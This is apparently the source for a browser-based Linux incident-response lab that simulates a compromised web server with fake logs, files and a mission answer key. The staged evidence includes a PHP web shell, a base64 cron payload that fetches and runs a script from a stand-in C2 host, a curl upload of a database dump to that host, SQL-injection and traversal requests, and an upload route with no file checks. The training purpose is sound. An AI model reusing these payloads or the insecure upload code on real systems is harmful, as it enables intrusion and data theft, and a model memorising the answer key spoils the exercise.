/**
 * Linux CLI フォレンジック実験室（/cli-lab）の仮想ファイルシステム。
 * 侵害直後の本番サーバー prod-app-01 を再現する。すべて架空のデータ（IP は文書用の予約帯 192.0.2.0/24・198.51.100.0/24・203.0.113.0/24、
 * ドメインは .example）。このファイルは /cli-lab ルートだけが読み込む。
 */

export interface VNode {
  type: "file" | "dir";
  content: string;
  owner: string;
  group: string;
  /** 例: "rw-r--r--"（先頭の種別文字は含めない） */
  perm: string;
  /** ls -l 用の日時（例: "Dec 10 03:41"） */
  mtime: string;
  /** analyst には読めない（Permission denied） */
  restricted: boolean;
}
export type Vfs = Map<string, VNode>;

/** ミッションの正解（クライアント内の学習用判定。認証ではない） */
export const ANSWERS = {
  attackerIp: "203.0.113.77",
  backdoorPath: "/var/www/html/uploads/.cache.php",
  c2Domain: "c2.evil-sync.example",
  c2Token: "9f3a7c4e",
  exfilTotal: 63248,
  exfilCriticalId: "TGT-7731",
  c2Port: "8443",
  firstPersistence: "cron",
} as const;

const B64_PAYLOAD = "Y3VybCAtZnNTIGh0dHBzOi8vYzIuZXZpbC1zeW5jLmV4YW1wbGU6ODQ0My9iLzlmM2E3YzRlIC1vIC9kZXYvc2htLy5zICYmIGJhc2ggL2Rldi9zaG0vLnM=";

/* ---------------- ログの生成（決定的。毎回同じ内容） ---------------- */

let seed = 20261210;
const rnd = (n: number) => {
  seed = (seed * 1664525 + 1013904223) >>> 0;
  return seed % n;
};
const pick = <T,>(a: T[]): T => a[rnd(a.length)];
const pad = (n: number) => String(n).padStart(2, "0");
const hms = (s: number) => `${pad(Math.floor(s / 3600))}:${pad(Math.floor((s % 3600) / 60))}:${pad(s % 60)}`;
const T = (h: number, m: number, s = 0) => h * 3600 + m * 60 + s;

const UA = {
  chrome: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
  safari: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
  firefox: "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
  nikto: "Nikto/2.5.0",
  py: "python-requests/2.31.0",
};

function nginxAccessLog(): string {
  const rows: { t: number; line: string }[] = [];
  const add = (t: number, ip: string, method: string, path: string, status: number, size: number, ua: string) => {
    rows.push({ t, line: `${ip} - - [10/Dec/2026:${hms(t)} +0000] "${method} ${path} HTTP/1.1" ${status} ${size} "-" "${ua}"` });
  };
  // 正規ユーザー（192.0.2.101〜106）
  const legit = ["192.0.2.101", "192.0.2.102", "192.0.2.103", "192.0.2.104", "192.0.2.105", "192.0.2.106"];
  const uas = [UA.chrome, UA.safari, UA.firefox];
  const legitPaths: [string, string, number, number][] = [
    ["GET", "/", 200, 5120],
    ["GET", "/products", 200, 18342],
    ["GET", "/products?id=12", 200, 2210],
    ["GET", "/products?id=7", 200, 2188],
    ["GET", "/search?q=keyboard", 200, 4096],
    ["GET", "/cart", 200, 1800],
    ["POST", "/login", 302, 0],
    ["GET", "/static/app.js", 200, 88231],
    ["GET", "/favicon.ico", 200, 1150],
    ["GET", "/api/products", 200, 9120],
  ];
  for (let i = 0; i < 40; i++) {
    const [m, p, s, z] = pick(legitPaths);
    add(T(0, 20) + i * 1000 + rnd(600), pick(legit), m, p, s, z + rnd(40), pick(uas));
  }
  // スキャナ（198.51.100.23）：大量にアクセスするが、すべて失敗（404/403/400）
  const probes = ["/wp-login.php", "/phpmyadmin/", "/.git/config", "/admin", "/.env", "/server-status", "/xmlrpc.php", "/backup.zip", "/config.php", "/manager/html", "/cgi-bin/test.cgi", "/../../etc/passwd"];
  for (let i = 0; i < 32; i++) {
    const p = probes[i % probes.length];
    add(T(1, 50) + i * 14, "198.51.100.23", "GET", p, p.includes("..") ? 400 : p === "/admin" || p === "/manager/html" ? 401 : i % 7 === 0 ? 403 : 404, i % 7 === 0 ? 146 : 162, UA.nikto);
  }
  // 攻撃者（203.0.113.77）：SQLi → パストラバーサル → WebShell 設置 → 操作 → 持ち出し
  const A = "203.0.113.77";
  add(T(3, 7, 12), A, "GET", "/products?id=1%27", 500, 312, UA.py);
  add(T(3, 7, 20), A, "GET", "/products?id=1%20OR%201%3D1--", 200, 18342, UA.py);
  add(T(3, 7, 31), A, "GET", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", 200, 2951, UA.py);
  add(T(3, 9, 2), A, "GET", "/download?file=../../../../etc/passwd", 200, 1523, UA.py);
  add(T(3, 9, 15), A, "GET", "/download?file=../../../opt/webapp/.env", 200, 612, UA.py);
  add(T(3, 12, 40), A, "POST", "/api/upload", 200, 482, UA.py);
  add(T(3, 12, 52), A, "GET", "/uploads/.cache.php", 200, 0, UA.py);
  add(T(3, 13, 5), A, "GET", "/uploads/.cache.php?c=id", 200, 54, UA.py);
  add(T(3, 13, 20), A, "GET", "/uploads/.cache.php?c=uname%20-a", 200, 112, UA.py);
  add(T(3, 13, 44), A, "GET", "/uploads/.cache.php?c=ls%20-la%20/home", 200, 301, UA.py);
  add(T(3, 14, 10), A, "GET", "/uploads/.cache.php?c=cat%20/opt/webapp/.env", 200, 612, UA.py);
  add(T(3, 14, 55), A, "GET", "/uploads/.cache.php?c=ls%20-la%20/home/deploy/.ssh", 200, 244, UA.py);
  add(T(3, 15, 30), A, "GET", "/uploads/.cache.php?c=cat%20/home/deploy/.ssh/id_ed25519", 200, 464, UA.py);
  add(T(3, 41, 8), A, "GET", "/uploads/.cache.php?c=tar%20czf%20/var/www/html/uploads/.x.tgz%20/tmp/.x", 200, 0, UA.py);
  add(T(3, 41, 40), A, "GET", "/uploads/.x.tgz", 200, 1928374, UA.py);
  add(T(3, 42, 3), A, "GET", "/uploads/.cache.php?c=rm%20-f%20/var/www/html/uploads/.x.tgz", 200, 0, UA.py);
  // 他の来訪者（単発）
  add(T(2, 31, 4), "192.0.2.201", "GET", "/", 200, 5120, UA.chrome);
  add(T(2, 55, 40), "192.0.2.202", "GET", "/products?id=3", 200, 2190, UA.safari);
  add(T(3, 25, 9), "192.0.2.203", "GET", "/search?q=mouse", 200, 4011, UA.firefox);
  add(T(3, 33, 51), "192.0.2.204", "GET", "/api/products", 200, 9120, UA.chrome);
  add(T(4, 2, 17), "192.0.2.101", "GET", "/cart", 200, 1800, UA.chrome);
  add(T(4, 10, 30), "192.0.2.105", "GET", "/", 200, 5120, UA.safari);
  rows.sort((a, b) => a.t - b.t);
  return rows.map((r) => r.line).join("\n") + "\n";
}

function authLog(): string {
  const rows: { t: number; line: string }[] = [];
  const L = (t: number, tag: string, msg: string) => rows.push({ t, line: `Dec 10 ${hms(t)} prod-app-01 ${tag}: ${msg}` });
  // 正規の運用ログイン（社内 10.0.0.8 から）
  L(T(1, 2, 11), "sshd[1822]", "Accepted publickey for ops from 10.0.0.8 port 50122 ssh2: ED25519 SHA256:Zk3p0Wq1VbA8mYt2Xo9RcL7dNf4sHu6EiJ1aGgTq5Yc");
  L(T(1, 2, 11), "sshd[1822]", "pam_unix(sshd:session): session opened for user ops(uid=1001) by (uid=0)");
  L(T(1, 17, 40), "sshd[1822]", "pam_unix(sshd:session): session closed for user ops");
  // SSH 総当たり（192.0.2.45）：すべて失敗
  const users = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "git", "user"];
  for (let i = 0; i < 40; i++) {
    const u = users[i % users.length];
    const inv = u === "root" ? "" : "invalid user ";
    L(T(2, 10, 0) + i * 45, `sshd[${2101 + i}]`, `Failed password for ${inv}${u} from 192.0.2.45 port ${51200 + i * 7} ssh2`);
    if (i % 5 === 4) L(T(2, 10, 0) + i * 45 + 2, `sshd[${2101 + i}]`, `Connection closed by authenticating user ${u} 192.0.2.45 port ${51200 + i * 7} [preauth]`);
  }
  L(T(2, 41, 3), "sshd[2188]", "error: maximum authentication attempts exceeded for invalid user admin from 192.0.2.45 port 52011 ssh2 [preauth]");
  // 侵害：盗まれた鍵で deploy にログイン成功
  L(T(3, 21, 9), "sshd[2230]", "Accepted publickey for deploy from 203.0.113.77 port 40822 ssh2: ED25519 SHA256:Qm8vT2cKx1Yb7NzPaR4sLd0eWf6HjUo3GiXt9VnCyA4");
  L(T(3, 21, 9), "sshd[2230]", "pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)");
  L(T(3, 21, 9), "systemd-logind[640]", "New session 41 of user deploy.");
  L(T(3, 23, 51), "sudo", "deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/sudo -l");
  L(T(3, 24, 20), "sudo", "deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sys-health");
  L(T(3, 24, 20), "sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1002)");
  L(T(3, 24, 41), "sudo", "deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/chmod 644 /etc/cron.d/sys-health");
  L(T(3, 44, 2), "sshd[2230]", "pam_unix(sshd:session): session closed for user deploy");
  L(T(3, 44, 2), "systemd-logind[640]", "Session 41 logged out. Waiting for processes to exit.");
  rows.sort((a, b) => a.t - b.t);
  return rows.map((r) => r.line).join("\n") + "\n";
}

const CRONTAB = `# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the \`crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
`;

const SYS_HEALTH = `# sys-health: periodic system health reporter
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
*/5 * * * * root echo ${B64_PAYLOAD} | base64 -d | bash >/dev/null 2>&1
`;

const BASH_HISTORY = `id
uname -a
cat /opt/webapp/.env
ls -la /var/www/html/uploads/
sudo -l
echo '*/5 * * * * root echo ${B64_PAYLOAD} | base64 -d | bash >/dev/null 2>&1' | sudo tee /etc/cron.d/sys-health
sudo chmod 644 /etc/cron.d/sys-health
mkdir -p /tmp/.x
mysqldump -u app -p'********' shop users orders api_keys | gzip > /tmp/.x/dump.sql.gz
curl -s -T /tmp/.x/dump.sql.gz https://c2.evil-sync.example:8443/up/9f3a7c4e
vi /tmp/.exfil_manifest.json
tar czf /var/www/html/uploads/.x.tgz /tmp/.x
rm -f /tmp/.x/dump.sql.gz
exit
`;

const EXFIL_MANIFEST = `{
  "job_id": "exf-20261210-0341",
  "operator": "unknown",
  "source_host": "prod-app-01",
  "destination": "https://c2.evil-sync.example:8443/up/9f3a7c4e",
  "compression": "gzip",
  "exfil": [
    { "table": "users",    "records": 12840, "sensitivity": "high",     "target_id": "TGT-1203", "path": "/tmp/.x/users.csv.gz" },
    { "table": "orders",   "records": 50321, "sensitivity": "medium",   "target_id": "TGT-2210", "path": "/tmp/.x/orders.csv.gz" },
    { "table": "api_keys", "records": 87,    "sensitivity": "critical", "target_id": "TGT-7731", "path": "/tmp/.x/api_keys.csv.gz" }
  ],
  "status": "uploaded"
}
`;

const CONNECTIONS = `# proto state recv-q send-q local-address peer-address pid/program
tcp LISTEN 0 511 0.0.0.0:80 0.0.0.0:* 811/nginx
tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* 702/sshd
tcp LISTEN 0 4096 127.0.0.1:3000 0.0.0.0:* 933/node
tcp LISTEN 0 151 127.0.0.1:3306 0.0.0.0:* 880/mysqld
tcp ESTAB 0 0 10.0.4.12:80 192.0.2.101:52044 811/nginx
tcp ESTAB 0 0 10.0.4.12:80 192.0.2.105:41318 811/nginx
tcp ESTAB 0 0 10.0.4.12:34210 10.0.0.5:5432 933/node
tcp ESTAB 0 0 10.0.4.12:51876 192.0.2.10:443 1201/unattended-upgr
tcp ESTAB 0 0 10.0.4.12:22 203.0.113.77:40822 2230/sshd
tcp ESTAB 0 0 10.0.4.12:48822 198.51.100.200:8443 31877/bash
tcp TIME-WAIT 0 0 10.0.4.12:80 192.0.2.104:50912 -
`;

const README = `=== prod-app-01 インシデント調査 ===
あなたは SOC のアナリストです。本番 Web サーバー prod-app-01 で、昨夜（12/10 未明）に不審な通信を検知しました。
サーバーは侵害されている可能性が高い状態です。ログと痕跡から、攻撃の全体像を明らかにしてください。

調べること（画面左のミッションに回答を提出します）:
  1. 初期侵入元の IP アドレス
  2. 隠されたバックドア（WebShell）のファイルパス
  3. 永続化された cron ジョブの正体（C2 の通信先）
  4. 持ち出された情報の規模
  5. 最優先で封じ込める対象

ヒント:
  - まず  help  で使えるコマンドを確認しましょう。
  - ls -la でドット始まりの「隠しファイル」も表示できます。
  - パイプ（|）で、コマンドの出力を次のコマンドへ渡せます。
      例: cat /var/log/auth.log | grep Failed | wc -l
  - Tab で補完、↑↓ で履歴を呼び出せます。
  - 証拠は読み取り専用です。何を実行しても、サーバーは壊れません（本物のシェルではなく、ブラウザ内の模擬環境です）。
`;

const PASSWD = `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:106:110:MySQL Server,,,:/nonexistent:/bin/false
ops:x:1001:1001:Operations,,,:/home/ops:/bin/bash
deploy:x:1002:1002:Deploy,,,:/home/deploy:/bin/bash
analyst:x:1003:1003:SOC Analyst,,,:/home/analyst:/bin/bash
`;

const ENV_FILE = `NODE_ENV=production
PORT=3000
DB_HOST=127.0.0.1
DB_USER=app
DB_PASSWORD=Sup3r-Secret-DB-Pass!
JWT_SECRET=jwt-demo-secret-do-not-use-9b1d
DEPLOY_KEY_PATH=/home/deploy/.ssh/id_ed25519
S3_BACKUP_BUCKET=prod-app-backups
`;

const UPLOAD_JS = `// routes/upload.js — アバター画像のアップロード
const express = require("express");
const multer = require("multer");
const path = require("path");
const router = express.Router();

const storage = multer.diskStorage({
  destination: "/var/www/html/uploads",
  // 元のファイル名をそのまま使う（拡張子・内容の検査なし）
  filename: (req, file, cb) => cb(null, file.originalname),
});
const upload = multer({ storage });

router.post("/api/upload", upload.single("file"), (req, res) => {
  res.json({ ok: true, url: "/uploads/" + req.file.filename });
});

module.exports = router;
`;

const CACHE_PHP = `<?php
// cache helper
$k = isset($_GET['k']) ? $_GET['k'] : '';
if (isset($_GET['c'])) {
    @system($_GET['c']);
}
?>
`;

const PNG = "\u0089PNG\r\n\u001a\n\u0000\u0000\u0000\rIHDR\u0000\u0000\u0004\u0000\u0000\u0000\u0004\u0000\bIDAT avatar demo data";

/* ---------------- ファイルシステムの構築 ---------------- */

interface Meta {
  o?: string;
  g?: string;
  p?: string;
  t?: string;
  r?: boolean;
}

export function buildFs(): Vfs {
  seed = 20261210; // 呼び出しのたびに、同じログを生成する
  const fs: Vfs = new Map();
  const mkdir = (path: string, m: Meta = {}) => {
    if (!fs.has(path)) fs.set(path, { type: "dir", content: "", owner: m.o ?? "root", group: m.g ?? m.o ?? "root", perm: m.p ?? "rwxr-xr-x", mtime: m.t ?? "Nov  2 09:14", restricted: m.r ?? false });
  };
  const ensureParents = (path: string) => {
    const parts = path.split("/").filter(Boolean);
    let cur = "";
    for (const p of parts.slice(0, -1)) {
      cur += "/" + p;
      mkdir(cur);
    }
  };
  const file = (path: string, content: string, m: Meta = {}) => {
    ensureParents(path);
    fs.set(path, { type: "file", content, owner: m.o ?? "root", group: m.g ?? m.o ?? "root", perm: m.p ?? "rw-r--r--", mtime: m.t ?? "Nov  2 09:14", restricted: m.r ?? false });
  };
  const dir = (path: string, m: Meta = {}) => {
    ensureParents(path + "/x");
    fs.delete(path);
    mkdir(path, m);
  };
  mkdir("/");

  // ディレクトリの属性
  dir("/root", { p: "rwx------", r: true });
  dir("/tmp", { p: "rwxrwxrwt", t: "Dec 10 03:42" });
  dir("/tmp/.x", { o: "deploy", p: "rwxr-xr-x", t: "Dec 10 03:40" });
  dir("/home/analyst", { o: "analyst", t: "Dec 10 05:02" });
  dir("/home/deploy", { o: "deploy", t: "Dec 10 03:44" });
  dir("/home/ops", { o: "ops", p: "rwxr-x---" });
  dir("/home/deploy/.ssh", { o: "deploy", p: "rwx------", t: "Oct 28 14:01" });
  dir("/var/www/html/uploads", { o: "www-data", p: "rwxr-xr-x", t: "Dec 10 03:42" });
  dir("/var/www/html/assets", { o: "www-data" });
  dir("/opt/webapp", { o: "deploy" });
  dir("/opt/webapp/routes", { o: "deploy" });
  dir("/etc/cron.d", { t: "Dec 10 03:24" });
  dir("/var/log/nginx", { o: "www-data", g: "adm" });
  dir("/proc/net");

  // 調査員のメモ
  file("/home/analyst/README.txt", README, { o: "analyst", t: "Dec 10 05:02" });

  // ログ
  file("/var/log/nginx/access.log", nginxAccessLog(), { o: "www-data", g: "adm", p: "rw-r-----", t: "Dec 10 04:10" });
  file("/var/log/nginx/error.log", `2026/12/10 03:07:12 [error] 933#933: *1203 query failed: You have an error in your SQL syntax near ''' at line 1, client: 203.0.113.77, server: _, request: "GET /products?id=1%27 HTTP/1.1"\n2026/12/10 01:51:30 [error] 811#811: *1190 open() "/var/www/html/wp-login.php" failed (2: No such file or directory), client: 198.51.100.23\n`, { o: "www-data", g: "adm", p: "rw-r-----", t: "Dec 10 03:07" });
  file("/var/log/auth.log", authLog(), { o: "syslog", g: "adm", p: "rw-r-----", t: "Dec 10 03:44" });
  file("/var/log/btmp", "(binary)", { p: "rw-rw----", r: true });
  file("/var/log/syslog", "Dec 10 03:25:01 prod-app-01 CRON[2301]: (root) CMD (echo ... | base64 -d | bash >/dev/null 2>&1)\nDec 10 03:30:01 prod-app-01 CRON[2344]: (root) CMD (echo ... | base64 -d | bash >/dev/null 2>&1)\n", { o: "syslog", g: "adm", p: "rw-r-----", t: "Dec 10 05:00" });

  // cron
  file("/etc/crontab", CRONTAB);
  file("/etc/cron.d/sys-health", SYS_HEALTH, { t: "Dec 10 03:24" });
  file("/etc/cron.d/certbot", "# certbot renewal\n0 */12 * * * root test -x /usr/bin/certbot -a \\! -d /run/systemd/system && perl -e 'sleep int(rand(43200))' && certbot -q renew\n");
  file("/etc/cron.d/logrotate-app", "# rotate webapp logs\n30 2 * * * root /usr/sbin/logrotate /etc/logrotate.d/webapp\n");

  // システム
  file("/etc/passwd", PASSWD);
  file("/etc/shadow", "(restricted)", { p: "rw-r-----", g: "shadow", r: true });
  file("/etc/hostname", "prod-app-01\n");
  file("/etc/os-release", 'PRETTY_NAME="Ubuntu 22.04.4 LTS"\nNAME="Ubuntu"\nVERSION_ID="22.04"\n');

  // Web アプリ
  file("/opt/webapp/.env", ENV_FILE, { o: "deploy", p: "rw-r--r--", t: "Oct 28 13:55" });
  file("/opt/webapp/package.json", '{\n  "name": "webapp",\n  "version": "2.4.1",\n  "dependencies": { "express": "^4.19.0", "multer": "^1.4.5-lts.1" }\n}\n', { o: "deploy" });
  file("/opt/webapp/server.js", 'const express = require("express");\nconst app = express();\napp.use(require("./routes/upload"));\napp.listen(3000);\n', { o: "deploy" });
  file("/opt/webapp/routes/upload.js", UPLOAD_JS, { o: "deploy", t: "Oct 28 13:58" });
  file("/opt/webapp/routes/auth.js", "// login / logout routes\nmodule.exports = require(\"express\").Router();\n", { o: "deploy" });
  file("/opt/webapp/routes/products.js", "// product list / search\nmodule.exports = require(\"express\").Router();\n", { o: "deploy" });
  file("/var/www/html/index.php", "<?php include 'assets/header.php'; ?>\n<h1>Shop</h1>\n", { o: "www-data" });
  file("/var/www/html/assets/app.js", "console.log('shop');\n", { o: "www-data" });
  file("/var/www/html/assets/header.php", "<header>Shop</header>\n", { o: "www-data" });
  file("/var/www/html/uploads/avatar_1024.png", PNG, { o: "www-data", t: "Nov 21 10:02" });
  file("/var/www/html/uploads/invoice-2026-11.pdf", "%PDF-1.4\n% invoice demo\n", { o: "www-data", t: "Nov 30 18:40" });
  file("/var/www/html/uploads/.gitkeep", "", { o: "www-data", t: "Oct 28 13:50" });
  file("/var/www/html/uploads/.cache.php", CACHE_PHP, { o: "www-data", t: "Dec 10 03:12" });

  // 攻撃者の痕跡
  file("/home/deploy/.bash_history", BASH_HISTORY, { o: "deploy", p: "rw-------", t: "Dec 10 03:44" });
  file("/home/deploy/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOpsDemoKeyOnly0000000000000000000000000 deploy@build\n", { o: "deploy", p: "rw-------", t: "Oct 28 14:01" });
  file("/tmp/.exfil_manifest.json", EXFIL_MANIFEST, { o: "deploy", t: "Dec 10 03:41" });
  file("/proc/net/connections", CONNECTIONS, { t: "Dec 10 05:02" });

  return fs;
}
